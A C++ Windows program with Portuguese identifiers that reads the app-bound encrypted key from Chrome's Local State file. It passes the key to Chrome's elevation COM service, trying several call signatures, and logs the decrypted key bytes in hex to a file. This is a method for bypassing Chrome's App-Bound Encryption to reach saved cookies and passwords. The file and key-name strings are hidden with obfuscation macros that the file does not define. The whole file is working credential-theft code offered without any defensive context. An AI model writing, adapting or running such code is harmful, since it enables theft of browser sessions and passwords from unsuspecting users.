#include <windows.h>
#include <objbase.h>
#include <cstdio>
#include <string>
#include <vector>

static const CLSID CLSID_Elevator =
    {0x708860E0, 0xF641, 0x4611, {0x88, 0x95, 0x7D, 0x86, 0x7D, 0xD3, 0x67, 0x5B}};
static const IID IID_Elevator =
    {0x1BF5208B, 0x295F, 0x4992, {0xB5, 0xF4, 0x3A, 0x9B, 0xB6, 0x49, 0x48, 0x38}};

typedef HRESULT(STDMETHODCALLTYPE* Fn2)(void*, BSTR, BSTR*);
typedef HRESULT(STDMETHODCALLTYPE* Fn3)(void*, BSTR, BSTR*, BSTR*);
typedef HRESULT(STDMETHODCALLTYPE* Fn3b)(void*, BSTR, BSTR, BSTR*);
typedef HRESULT(STDMETHODCALLTYPE* Fn4)(void*, BSTR, BSTR, BSTR, BSTR*);

static std::string ler(const wchar_t* caminho) {
    HANDLE f = CreateFileW(caminho, GENERIC_READ, FILE_SHARE_READ | FILE_SHARE_WRITE,
                           nullptr, OPEN_EXISTING, 0, nullptr);
    if (f == INVALID_HANDLE_VALUE) return {};
    LARGE_INTEGER t; GetFileSizeEx(f, &t);
    std::string d(static_cast<size_t>(t.QuadPart), '\0');
    DWORD l = 0; ReadFile(f, d.data(), (DWORD)d.size(), &l, nullptr); CloseHandle(f);
    d.resize(l); return d;
}

int main(int argc, char** argv) {
    const int variante = argc > 1 ? std::atoi(argv[1]) : 1;
    FILE* out = std::fopen("sig_result.txt", "a");
    if (!out) return 1;
    wchar_t base[MAX_PATH] = {};
    GetEnvironmentVariableW(L"LOCALAPPDATA", base, MAX_PATH);
    const std::string json = ler((std::wstring(base) + XOBFW(L"\\Google\\Chrome\\User Data\\Local State")).c_str());
    const std::string agulha = XOBF("\"app_bound_encrypted_key\"");
    size_t pos = json.find(agulha);
    if (pos == std::string::npos) { std::fclose(out); return 2; }
    pos += agulha.size();
    while (pos < json.size() && json[pos] != '"') ++pos;
    ++pos;
    const std::string b64 = json.substr(pos, json.find('"', pos) - pos);
    DWORD tam = 0;
    CryptStringToBinaryA(b64.c_str(), (DWORD)b64.size(), CRYPT_STRING_BASE64, nullptr, &tam, nullptr, nullptr);
    std::vector<unsigned char> bruto(tam);
    CryptStringToBinaryA(b64.c_str(), (DWORD)b64.size(), CRYPT_STRING_BASE64, bruto.data(), &tam, nullptr, nullptr);
    const std::string payload(reinterpret_cast<const char*>(bruto.data() + 4), tam - 4);

    CoInitializeEx(nullptr, COINIT_APARTMENTTHREADED);
    void* obj = nullptr;
    if (FAILED(CoCreateInstance(CLSID_Elevator, nullptr, CLSCTX_LOCAL_SERVER, IID_Elevator, &obj))) {
        std::fprintf(out, "v%d: criacao falhou\n", variante);
        std::fclose(out);
        return 3;
    }
    void** vt = *reinterpret_cast<void***>(obj);
    BSTR entrada = SysAllocStringByteLen(payload.data(), (UINT)payload.size());
    BSTR vazio = SysAllocString(L"");
    BSTR vazio2 = SysAllocString(L"");
    BSTR saida = nullptr;
    HRESULT r = E_FAIL;
    switch (variante) {
        case 1: r = reinterpret_cast<Fn2>(vt[3])(obj, entrada, &saida); break;
        case 2: r = reinterpret_cast<Fn3>(vt[3])(obj, entrada, &vazio, &saida); break;
        case 3: r = reinterpret_cast<Fn3b>(vt[3])(obj, entrada, vazio, &saida); break;
        case 4: r = reinterpret_cast<Fn4>(vt[3])(obj, entrada, vazio, vazio2, &saida); break;
    }
    std::fprintf(out, "v%d (slot3): hr=0x%08lx", variante, (unsigned long)r);
    if (saida) {
        const UINT n = SysStringByteLen(saida);
        std::fprintf(out, " saida=%u bytes", n);
        if (n > 0 && n <= 64) {
            const unsigned char* p = reinterpret_cast<const unsigned char*>(saida);
            std::fprintf(out, " hex=");
            for (UINT i = 0; i < n; ++i) std::fprintf(out, "%02x", p[i]);
        }
        SysFreeString(saida);
    }
    std::fprintf(out, "\n");
    SysFreeString(entrada); SysFreeString(vazio); SysFreeString(vazio2);
    reinterpret_cast<IUnknown*>(obj)->Release();
    CoUninitialize();
    std::fclose(out);
    return 0;
}
